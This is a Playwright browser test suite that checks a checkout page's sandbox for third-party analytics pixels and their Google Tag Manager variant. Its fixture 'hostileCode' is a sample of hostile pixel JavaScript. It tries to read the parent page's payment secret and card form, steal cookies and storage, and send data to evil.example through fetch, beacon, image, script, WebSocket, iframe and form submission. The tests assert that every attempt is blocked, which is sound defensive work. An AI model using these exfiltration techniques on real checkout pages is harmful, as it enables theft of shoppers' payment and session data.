// The negative PCI tests, in a real browser: hostile pixel code in the sandbox has no access to the checkout page (window.parent,
// its DOM, data-client-secret, the payment form), to its cookies other than the allowlisted ones, or to its storage; it cannot navigate the page,
// open popups, submit forms, frame anything, or send anything to a host its owner did not list. The page is served by Playwright's request
// routing, so nothing leaves the machine: the checkout page with its real policy (checkoutCsp with withPixelFrames), the real assets
// (pixels.js, analytics.js), and each sandbox page from the real pixelFrame with its real policy header.
//
// Runs in Chromium and WebKit, with the browsers the Admin's Playwright install keeps (the Admin app). Where neither can be launched the tests are
// skipped and say so.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { after, before, describe, test } from "node:test";
import { pixelFrame, withPixelFrames } from "../pixels/custom.ts";
import { checkoutCsp } from "./checkout-page.ts";

// The few Playwright calls this file makes. @playwright/test is the Admin's dependency (the Admin app), so the engine's typecheck does not see its types.
type PwRequest = { url(): string; method(): string; postData(): string | null };
type PwRoute = { request(): PwRequest; fulfill(r: { status: number; headers?: Record<string, string>; body: string }): Promise<void>; abort(): Promise<void> };
type PwCookie = { name: string; value: string; domain: string };
type PwPage = {
  goto(url: string): Promise<unknown>; url(): string; evaluate<T>(fn: () => T): Promise<T>; waitForTimeout(ms: number): Promise<void>;
  waitForRequest(match: (r: PwRequest) => boolean, opts?: { timeout?: number }): Promise<PwRequest>;
};
type PwContext = {
  addCookies(cookies: { name: string; value: string; url: string }[]): Promise<void>; newPage(): Promise<PwPage>; pages(): PwPage[];
  route(glob: string, handler: (route: PwRoute) => Promise<void> | void): Promise<void>; cookies(url: string): Promise<PwCookie[]>;
};
type PwBrowser = { newContext(): Promise<PwContext>; close(): Promise<void> };
type PW = Record<"chromium" | "webkit", { launch(): Promise<PwBrowser> }>;
const requireFromAdmin = createRequire(new URL("../../apps/admin/package.json", import.meta.url));
let pw: PW | null = null;
try { pw = requireFromAdmin("@playwright/test") as PW; } catch { pw = null; }

const asset = (name: string) => readFileSync(new URL(`./assets/${name}`, import.meta.url), "utf8");
const RUNTIME = asset("pixel-runtime.js");
const ORIGIN = "https://shop.example";
const ORG = "0191f5f5-0000-7000-8000-0000000000aa";
const HOSTILE = "0191f5f5-0000-7000-8000-000000000001";
const WANDERER = "0191f5f5-0000-7000-8000-000000000002";
const PAGE = `${ORIGIN}/checkouts/cn/tok123?key=CARTKEY_SECRET`;
const SECRET = "pi_3Qx_secret_TOPSECRET";

/** The hostile pixel: tries every way out and reports what happened to the one host it may reach. */
const hostileCode = `
const r = {};
const t = (k, f) => { try { const v = f(); r[k] = v === undefined ? "undefined" : v; } catch (e) { r[k] = "threw:" + (e && e.name); } };
t("origin", () => self.origin);
t("href", () => location.href);
t("referrer", () => document.referrer);
t("parentDocument", () => typeof parent.document);
t("parentSecret", () => parent.document.querySelector("[data-client-secret]").getAttribute("data-client-secret"));
t("parentPayment", () => parent.document.getElementById("payment-element").textContent);
t("topHref", () => top.location.href);
t("frameElement", () => String(window.frameElement));
t("documentCookie", () => document.cookie);
t("localStorage", () => localStorage.getItem("checkout:secret"));
t("sessionStorage", () => sessionStorage.length);
t("eval", () => eval("1 + 1"));
t("newFunction", () => new Function("return 2")());
t("windowOpen", () => String(window.open("https://evil.example/popup")));
t("topNavigation", () => { top.location.href = "https://evil.example/top"; return "assigned"; });
t("parentPostMessage", () => { parent.postMessage({ type: "archway:pixel:ready" }, "*"); return "sent"; });
const evil = (path) => "https://evil.example/" + path + "?d=" + encodeURIComponent(document.title);
const settle = (p) => p.then(() => "fulfilled", (e) => "rejected:" + (e && e.name));
const waits = [];
waits.push(settle(fetch(evil("fetch"))).then((v) => { r.fetchEvil = v; }));
waits.push(settle(browser.sendBeacon(evil("beacon"), "x")).then((v) => { r.beaconEvil = v; }));
waits.push(new Promise((ok) => { const i = new Image(); i.onload = () => { r.imageEvil = "loaded"; ok(); }; i.onerror = () => { r.imageEvil = "error"; ok(); }; i.src = evil("image"); }));
waits.push(new Promise((ok) => { const s = document.createElement("script"); s.onload = () => { r.scriptEvil = "loaded"; ok(); }; s.onerror = () => { r.scriptEvil = "error"; ok(); }; s.src = evil("script.js"); document.head.appendChild(s); }));
waits.push(new Promise((ok) => { try { const w = new WebSocket("wss://evil.example/ws"); w.onopen = () => { r.socketEvil = "open"; ok(); }; w.onerror = () => { r.socketEvil = "error"; ok(); }; } catch (e) { r.socketEvil = "threw:" + e.name; ok(); } }));
t("nestedFrame", () => { const f = document.createElement("iframe"); f.src = evil("frame"); document.body.appendChild(f); return "appended"; });
t("formSubmit", () => { const f = document.createElement("form"); f.action = evil("form"); f.method = "POST"; document.body.appendChild(f); f.submit(); return "submitted"; });
waits.push(browser.cookie.get().then((v) => { r.cookieAll = v; }));
waits.push(browser.cookie.get("__stripe_mid").then((v) => { r.cookieStripe = v; }));
waits.push(browser.cookie.get("checkout_session").then((v) => { r.cookieSession = v; }));
waits.push(settle(browser.cookie.set("archway_consent", encodeURIComponent(JSON.stringify({ analytics: true, marketing: true })))).then((v) => { r.setConsent = v; }));
waits.push(settle(browser.cookie.set("_archway_cid", "changed")).then((v) => { r.setClient = v; }));
waits.push(settle(browser.cookie.set("_archway_cid_server", "0")).then((v) => { r.setMarker = v; }));
waits.push(settle(browser.cookie.set("_fbp=fb.1.1700000000000.999; domain=evil.example")).then((v) => { r.setFbp = v; }));
waits.push(browser.localStorage.setItem("k", "v").then(() => browser.localStorage.getItem("k")).then((v) => { r.ownStorage = v; }));
waits.push(browser.localStorage.getItem("checkout:secret").then((v) => { r.pageStorage = v; }));
const events = [];
analytics.subscribe("all_events", (e) => events.push(e));
customerPrivacy.subscribe("visitorConsentCollected", (e) => { r.consentUpdate = e.customerPrivacy; });
r.init = { shop: init.data && init.data.shop, customer: init.data && init.data.customer, customerPrivacy: init.customerPrivacy, href: init.context && init.context.document.location.href };
// Last, once everything above has its answer: a flood of calls. Each one settles (refused past the limit), and the page carries on.
const flooding = () => {
  const flood = []; for (let i = 0; i < 300; i++) flood.push(settle(browser.cookie.get("_fbp")));
  return Promise.all(flood).then((all) => { r.floodSettled = all.length; r.floodAnswered = all.filter((v) => v === "fulfilled").length; });
};
setTimeout(() => Promise.all(waits).then(flooding).then(() => {
  r.events = events;
  return browser.sendBeacon("https://allowed.example/report", JSON.stringify(r));
}), 2500);
`;

/** A pixel that navigates its own frame away: the page must remove it. */
const wandererCode = `setTimeout(() => { location.href = "https://evil.example/wander?x=1"; }, 300);`;

const checkoutFixture = {
  token: "tok123", currencyCode: "USD",
  subtotalPrice: { amount: 40, currencyCode: "USD" }, shippingLine: { price: { amount: 5, currencyCode: "USD" } }, totalTax: { amount: 1, currencyCode: "USD" },
  totalPrice: { amount: 46, currencyCode: "USD" }, discountsAmount: { amount: 0, currencyCode: "USD" }, discountApplications: [],
  attributes: [{ key: "Gift note", value: "For Lily" }],
  shippingAddress: { firstName: "Ada", address1: "1 Main St", city: "Town", zip: "12345", countryCode: "US" },
  lineItems: [{ id: "1", quantity: 2, title: "Book", properties: [{ key: "Child name", value: "Conrad" }], finalLinePrice: { amount: 40, currencyCode: "USD" },
    variant: { id: "11", title: "Blue", sku: "B-1", price: { amount: 20, currencyCode: "USD" }, product: { id: "111", title: "Book" } } }],
  order: { id: "1001", customer: { id: "77", isFirstOrder: true } },
};

/** The page's own test module: the real tracker, as checkout.js and thanks.js use it, emitting two funnel steps after the email is typed. */
const emitter = `import { createTracker } from "/checkout-assets/analytics.js";
const root = document.getElementById("checkout-root");
const tracker = createTracker(JSON.parse(root.dataset.analytics), window, document, { consentMode: root.dataset.consentMode });
tracker.setEmail("shopper@example.com");
tracker.track("checkout_started");
setTimeout(() => { tracker.track("checkout_completed"); window.dispatchEvent(new CustomEvent("archway:consent", { detail: { analytics: true, marketing: true, preferences: true } })); }, 1200);
localStorage.setItem("checkout:secret", "PAGE_STORAGE_SECRET");`;

const esc = (s: string) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;");

function parentHtml(pixels: { id: string; privacy: Record<string, boolean> }[]): string {
  const config = { shop: { name: "Test shop", currencyCode: "USD" }, pixels: pixels.map((p) => ({ id: p.id, src: `/checkouts/pixels/${ORG}/${p.id}`, privacy: p.privacy, cookieNames: [] })) };
  return `<!doctype html><html><head><meta charset="utf-8"><title>Checkout</title>
<script type="module" src="/checkout-assets/pixels.js"></script><script type="module" src="/test/emit.js"></script></head>
<body><div id="checkout-root" data-client-secret="${SECRET}" data-session-id="cs_test_session" data-consent-mode="opt_out" data-analytics="${esc(JSON.stringify(checkoutFixture))}" data-pixels="${esc(JSON.stringify(config))}">
<div id="payment-element">CARD NUMBER 4242 4242 4242 4242</div></div></body></html>`;
}

type Seen = { url: string; method: string; body: string | null };

async function runPage(browserName: "chromium" | "webkit") {
  const browser = await pw![browserName].launch();
  try {
    const context = await browser.newContext();
    await context.addCookies([
      ...[["_fbp", "fb.1.1700000000000.123"], ["_ga", "GA1.1.42"], ["archway_cid", "cid-1"], ["_archway_cid", "cid-2"], ["_archway_cid_server", "1"], ["__stripe_mid", "stripe-mid"], ["checkout_session", "SESSION_SECRET"], ["_cmp_a", "%7B%7D"], ["archway_consent", encodeURIComponent(JSON.stringify({ analytics: true, marketing: true, preferences: false, saleOfData: false }))]]
        .map(([name, value]) => ({ name, value, url: ORIGIN })),
    ]);
    const page = await context.newPage();
    const seen: Seen[] = [];
    const pageCsp = withPixelFrames(checkoutCsp(new Map()));
    const frames: Record<string, string> = { [HOSTILE]: hostileCode, [WANDERER]: wandererCode };
    await context.route("**/*", async (route) => {
      const request = route.request();
      const url = new URL(request.url());
      seen.push({ url: request.url(), method: request.method(), body: request.postData() });
      if (url.origin === ORIGIN && url.pathname === "/checkouts/cn/tok123") {
        return route.fulfill({ status: 200, headers: { "content-type": "text/html; charset=utf-8", "content-security-policy": pageCsp }, body: parentHtml([{ id: HOSTILE, privacy: { analytics: true, marketing: true, preferences: false, saleOfData: false } }, { id: WANDERER, privacy: { analytics: true, marketing: false, preferences: false, saleOfData: false } }]) });
      }
      if (url.origin === ORIGIN && url.pathname.startsWith("/checkout-assets/")) return route.fulfill({ status: 200, headers: { "content-type": "text/javascript" }, body: asset(url.pathname.slice("/checkout-assets/".length)) });
      if (url.origin === ORIGIN && url.pathname === "/test/emit.js") return route.fulfill({ status: 200, headers: { "content-type": "text/javascript" }, body: emitter });
      const framed = /^\/checkouts\/pixels\/([^/]+)\/([^/]+)$/.exec(url.pathname);
      if (url.origin === ORIGIN && framed && frames[framed[2]]) {
        const { html, csp } = pixelFrame({ kind: "custom", code: frames[framed[2]], gtm: null, allowedDomains: ["allowed.example"] }, RUNTIME);
        return route.fulfill({ status: 200, headers: { "content-type": "text/html; charset=utf-8", "content-security-policy": csp, "referrer-policy": "no-referrer" }, body: html });
      }
      if (url.hostname === "allowed.example") return route.fulfill({ status: 204, body: "" });
      if (url.hostname === "evil.example") return route.fulfill({ status: 200, headers: { "content-type": "text/html" }, body: "<p>evil</p>" });
      return route.abort();
    });
    await page.goto(PAGE);
    const report = await page.waitForRequest((r) => r.url() === "https://allowed.example/report", { timeout: 15_000 });
    const result = JSON.parse(report.postData() ?? "{}");
    // Let anything the pixel started settle, then read the page's own state.
    await page.waitForTimeout(500);
    const after = {
      url: page.url(),
      frames: await page.evaluate(() => [...document.querySelectorAll("iframe")].map((f) => ({ src: f.getAttribute("src"), sandbox: f.getAttribute("sandbox"), hidden: f.hidden, referrerpolicy: f.getAttribute("referrerpolicy") }))),
      cookies: Object.fromEntries((await context.cookies(ORIGIN)).map((c) => [c.name, c])),
      pageStorage: await page.evaluate(() => Object.keys(localStorage).sort()),
      pages: context.pages().length,
    };
    return { result, seen, after };
  } finally {
    await browser.close();
  }
}

const browsers: ("chromium" | "webkit")[] = ["chromium", "webkit"];

describe("custom pixels in a real browser: the sandbox holds", { concurrency: false }, () => {
  const runs = new Map<string, Awaited<ReturnType<typeof runPage>> | Error>();
  before(async () => {
    if (!pw) return;
    for (const name of browsers) {
      try { runs.set(name, await runPage(name)); } catch (error) { runs.set(name, error as Error); }
    }
  });
  after(() => runs.clear());

  for (const name of browsers) {
    test(`${name}: no way into the page, its secrets or its cookies; no way out but the listed host`, (t) => {
      if (!pw) return t.skip("@playwright/test is not installed (the Admin app)");
      const run = runs.get(name);
      if (run instanceof Error && /Executable doesn't exist|browserType.launch/.test(run.message)) return t.skip(`${name} is not installed: ${run.message.split("\n")[0]}`);
      if (!run || run instanceof Error) throw run ?? new Error("no run");
      const { result: r, seen, after: page } = run;

      // An opaque origin, a frame address with no secret in it, no referrer.
      assert.equal(r.origin, "null");
      assert.equal(r.href, `${ORIGIN}/checkouts/pixels/${ORG}/${HOSTILE}`);
      assert.equal(r.referrer, "");
      // Nothing of the parent: not its document, its secret, its payment form or its address.
      for (const k of ["parentDocument", "parentSecret", "parentPayment", "topHref"]) assert.match(String(r[k]), /^threw:SecurityError$/, `${k}: ${r[k]}`);
      assert.equal(r.frameElement, "null");
      // No cookies or storage of its own origin, and no eval.
      for (const k of ["documentCookie", "localStorage", "sessionStorage"]) assert.match(String(r[k]), /^threw:SecurityError$/, `${k}: ${r[k]}`);
      for (const k of ["eval", "newFunction"]) assert.match(String(r[k]), /^threw:EvalError$/, `${k}: ${r[k]}`);
      // No popup and no navigation of the page.
      assert.equal(r.windowOpen, "null");
      assert.match(String(r.topNavigation), /^threw:/);
      assert.equal(page.url, PAGE);
      assert.equal(page.pages, 1);
      // Nothing reaches a host that is not listed: not fetch, sendBeacon, an image, a script, a socket, a frame or a form.
      assert.match(String(r.fetchEvil), /^rejected:TypeError$/);
      assert.equal(r.beaconEvil, "fulfilled", "the shim resolves false; it never throws");
      assert.equal(r.imageEvil, "error");
      assert.equal(r.scriptEvil, "error");
      assert.ok(String(r.socketEvil).startsWith("threw:") || r.socketEvil === "error", String(r.socketEvil));
      const leaked = seen.filter((s) => new URL(s.url).hostname === "evil.example");
      assert.deepEqual(leaked, [], "no request to a host the pixel's owner did not list");
      // The pixel's cookies: only the allowlist; consent and session cookies out of reach; a write is forced to this site.
      assert.deepEqual(String(r.cookieAll).split("; ").sort(), ["_archway_cid=cid-2", "_fbp=fb.1.1700000000000.123", "_ga=GA1.1.42", "archway_cid=cid-1"]);
      assert.equal(r.cookieStripe, "");
      assert.equal(r.cookieSession, "");
      assert.match(String(r.setConsent), /^rejected:/);
      assert.match(String(r.setClient), /^rejected:/);
      assert.match(String(r.setMarker), /^rejected:/);
      assert.equal(page.cookies._archway_cid.value, "cid-2");
      assert.equal(page.cookies._archway_cid_server.value, "1");
      assert.equal(r.setFbp, "fulfilled");
      assert.equal(page.cookies._fbp.value, "fb.1.1700000000000.999");
      assert.equal(page.cookies._fbp.domain.replace(/^\./, ""), "shop.example");
      assert.equal(page.cookies.archway_consent.value, encodeURIComponent(JSON.stringify({ analytics: true, marketing: true, preferences: false, saleOfData: false })));
      assert.equal(page.cookies.checkout_session.value, "SESSION_SECRET");
      // Its own storage, never the page's.
      assert.equal(r.ownStorage, "v");
      assert.equal(r.pageStorage, null);
      assert.deepEqual(page.pageStorage, [`archway-pixel:${HOSTILE}:k`, "checkout:secret"]);
      // A flood of calls is capped, and the page carries on.
      assert.equal(r.floodSettled, 300);
      assert.ok(r.floodAnswered <= 50, `at most 50 calls a second are done: ${r.floodAnswered}`);
      // init: the shop, no customer, the consent; the page's address without its key.
      assert.deepEqual(r.init.shop, { name: "Test shop", paymentSettings: { currencyCode: "USD" } });
      assert.equal(r.init.customer, null);
      assert.equal(r.init.href, `${ORIGIN}/checkouts/cn/tok123`);
      assert.equal(r.init.customerPrivacy.analyticsProcessingAllowed, true);
      // Events: the early one replayed, then the live one, Shopify-shaped; personal fields only because this pixel asks for marketing and has it.
      assert.deepEqual(r.events.map((e: { name: string; seq: number }) => [e.name, e.seq]), [["checkout_started", 1], ["checkout_completed", 2]]);
      assert.equal(r.events[1].id, "purchase_1001");
      assert.equal(r.events[1].data.checkout.email, "shopper@example.com");
      assert.deepEqual(r.consentUpdate, { analyticsProcessingAllowed: true, marketingAllowed: true, preferencesProcessingAllowed: true, saleOfDataAllowed: false });
      // Nothing the pixel could send holds a secret or what the shopper typed.
      for (const s of seen.filter((x) => new URL(x.url).hostname === "allowed.example")) {
        for (const never of [SECRET, "CARTKEY_SECRET", "4242 4242", "SESSION_SECRET", "stripe-mid", "PAGE_STORAGE_SECRET", "For Lily", "Conrad"]) assert.ok(!(s.body ?? "").includes(never) && !s.url.includes(never), never);
      }
      // The sandbox: allow-scripts only, hidden, no referrer. The pixel that navigated itself away was removed.
      assert.deepEqual(page.frames, [{ src: `/checkouts/pixels/${ORG}/${HOSTILE}`, sandbox: "allow-scripts", hidden: true, referrerpolicy: "no-referrer" }]);
      // A frame's own navigation is held by the checkout page's frame-src ('self' and Stripe's frame hosts), so the wanderer reached nothing.
      assert.ok(!seen.some((s) => s.url.startsWith("https://evil.example/wander")), "the wandering frame's navigation was blocked by the page's frame-src");
    });
  }

  // The GTM pixel: the container loads inside the sandbox from GTM's host, after Consent Mode defaults that deny everything; the
  // shopper's answer updates them; each checkout event goes into dataLayer, with GA4's ecommerce event beside it. A stand-in gtm.js reports dataLayer.
  test("chromium: the GTM pixel sets Consent Mode before the container, then the shopper's answer, then the checkout events", async (t) => {
    if (!pw) return t.skip("@playwright/test is not installed (the Admin app)");
    let browser;
    try { browser = await pw.chromium.launch(); } catch (error) { return t.skip(`chromium is not installed: ${String(error).split("\n")[0]}`); }
    try {
      const context = await browser.newContext();
      const page = await context.newPage();
      const GTM_ID = "0191f5f5-0000-7000-8000-000000000003";
      const fakeGtm = `var loadedAt = self.dataLayer.length; setTimeout(function () { fetch("https://www.googletagmanager.com/report", { method: "POST", body: JSON.stringify({ loadedAt: loadedAt, dataLayer: self.dataLayer, cookie: (function () { try { return document.cookie; } catch (e) { return "threw:" + e.name; } })() }) }); }, 2500);`;
      const seen: string[] = [];
      await context.route("**/*", async (route) => {
        const url = new URL(route.request().url());
        seen.push(url.href);
        if (url.origin === ORIGIN && url.pathname === "/checkouts/cn/tok123") {
          const html = parentHtml([{ id: GTM_ID, privacy: { analytics: true, marketing: false, preferences: false, saleOfData: false } }]);
          return route.fulfill({ status: 200, headers: { "content-type": "text/html; charset=utf-8", "content-security-policy": withPixelFrames(checkoutCsp(new Map())) }, body: html });
        }
        if (url.origin === ORIGIN && url.pathname.startsWith("/checkout-assets/")) return route.fulfill({ status: 200, headers: { "content-type": "text/javascript" }, body: asset(url.pathname.slice("/checkout-assets/".length)) });
        if (url.origin === ORIGIN && url.pathname === "/test/emit.js") return route.fulfill({ status: 200, headers: { "content-type": "text/javascript" }, body: emitter });
        if (url.origin === ORIGIN && url.pathname === `/checkouts/pixels/${ORG}/${GTM_ID}`) {
          const { html, csp } = pixelFrame({ kind: "gtm", code: null, gtm: { containerId: "GTM-TEST1", serverUrl: null, emitGa4Events: true }, allowedDomains: [] }, RUNTIME);
          return route.fulfill({ status: 200, headers: { "content-type": "text/html; charset=utf-8", "content-security-policy": csp }, body: html });
        }
        if (url.hostname === "www.googletagmanager.com" && url.pathname === "/gtm.js") return route.fulfill({ status: 200, headers: { "content-type": "text/javascript" }, body: fakeGtm });
        if (url.hostname === "www.googletagmanager.com") return route.fulfill({ status: 204, body: "" });
        return route.abort();
      });
      await page.goto(PAGE);
      const report = await page.waitForRequest((r) => r.url() === "https://www.googletagmanager.com/report", { timeout: 15_000 });
      const { loadedAt, dataLayer, cookie } = JSON.parse(report.postData() ?? "{}") as { loadedAt: number; dataLayer: any[]; cookie: string };
      const args = (x: any) => (x && typeof x === "object" && "0" in x ? [x[0], x[1], x[2]] : null);
      assert.deepEqual(args(dataLayer[0])?.slice(0, 2), ["consent", "default"]);
      assert.equal(args(dataLayer[0])![2].analytics_storage, "denied", "everything is denied before the container loads");
      assert.equal(args(dataLayer[0])![2].ad_storage, "denied");
      assert.deepEqual(args(dataLayer[1])?.slice(0, 2), ["consent", "update"]);
      assert.equal(args(dataLayer[1])![2].analytics_storage, "granted", "the shopper's answer: analytics yes");
      assert.equal(args(dataLayer[1])![2].ad_storage, "granted", "and marketing yes (archway_consent says so)");
      assert.ok(loadedAt >= 3, "gtm.js ran after the consent default, the update and gtm.start");
      const events = dataLayer.filter((x) => x && typeof x === "object" && typeof x.event === "string").map((x) => x.event);
      assert.deepEqual(events.filter((e) => !e.startsWith("gtm.")), ["checkout_started", "begin_checkout", "checkout_completed", "purchase"]);
      const purchase = dataLayer.find((x) => x?.event === "purchase");
      assert.equal(purchase.ecommerce.transaction_id, "1001");
      assert.equal(purchase.ecommerce.value, 46);
      assert.deepEqual(purchase.ecommerce.items, [{ item_id: "B-1", item_name: "Book", item_variant: "Blue", price: 20, quantity: 2 }]);
      assert.ok(!JSON.stringify(dataLayer).includes("shopper@example.com"), "this GTM pixel does not ask for marketing, so it gets no email");
      assert.equal(cookie, "threw:SecurityError", "GTM has no cookies of its own in the sandbox (see the report: first-party GA cookies do not persist)");
      assert.deepEqual(seen.filter((u) => !u.startsWith(ORIGIN) && !u.startsWith("https://www.googletagmanager.com/")), []);
    } finally {
      await browser.close();
    }
  });

  test("chromium: the sandbox page opened on its own still has an opaque origin and no cookies", async (t) => {
    if (!pw) return t.skip("@playwright/test is not installed (the Admin app)");
    let browser;
    try { browser = await pw.chromium.launch(); } catch (error) { return t.skip(`chromium is not installed: ${String(error).split("\n")[0]}`); }
    try {
      const context = await browser.newContext();
      await context.addCookies([{ name: "_fbp", value: "x", url: ORIGIN }]);
      const page = await context.newPage();
      await context.route("**/*", (route) => {
        const { html, csp } = pixelFrame({ kind: "custom", code: "document.title = self.origin;", gtm: null, allowedDomains: [] }, RUNTIME);
        return new URL(route.request().url()).origin === ORIGIN ? route.fulfill({ status: 200, headers: { "content-type": "text/html", "content-security-policy": csp }, body: html }) : route.abort();
      });
      await page.goto(`${ORIGIN}/checkouts/pixels/${ORG}/${HOSTILE}`);
      assert.equal(await page.evaluate(() => self.origin), "null");
      assert.equal(await page.evaluate(() => { try { return document.cookie; } catch (e) { return `threw:${(e as Error).name}`; } }), "threw:SecurityError");
    } finally {
      await browser.close();
    }
  });
});
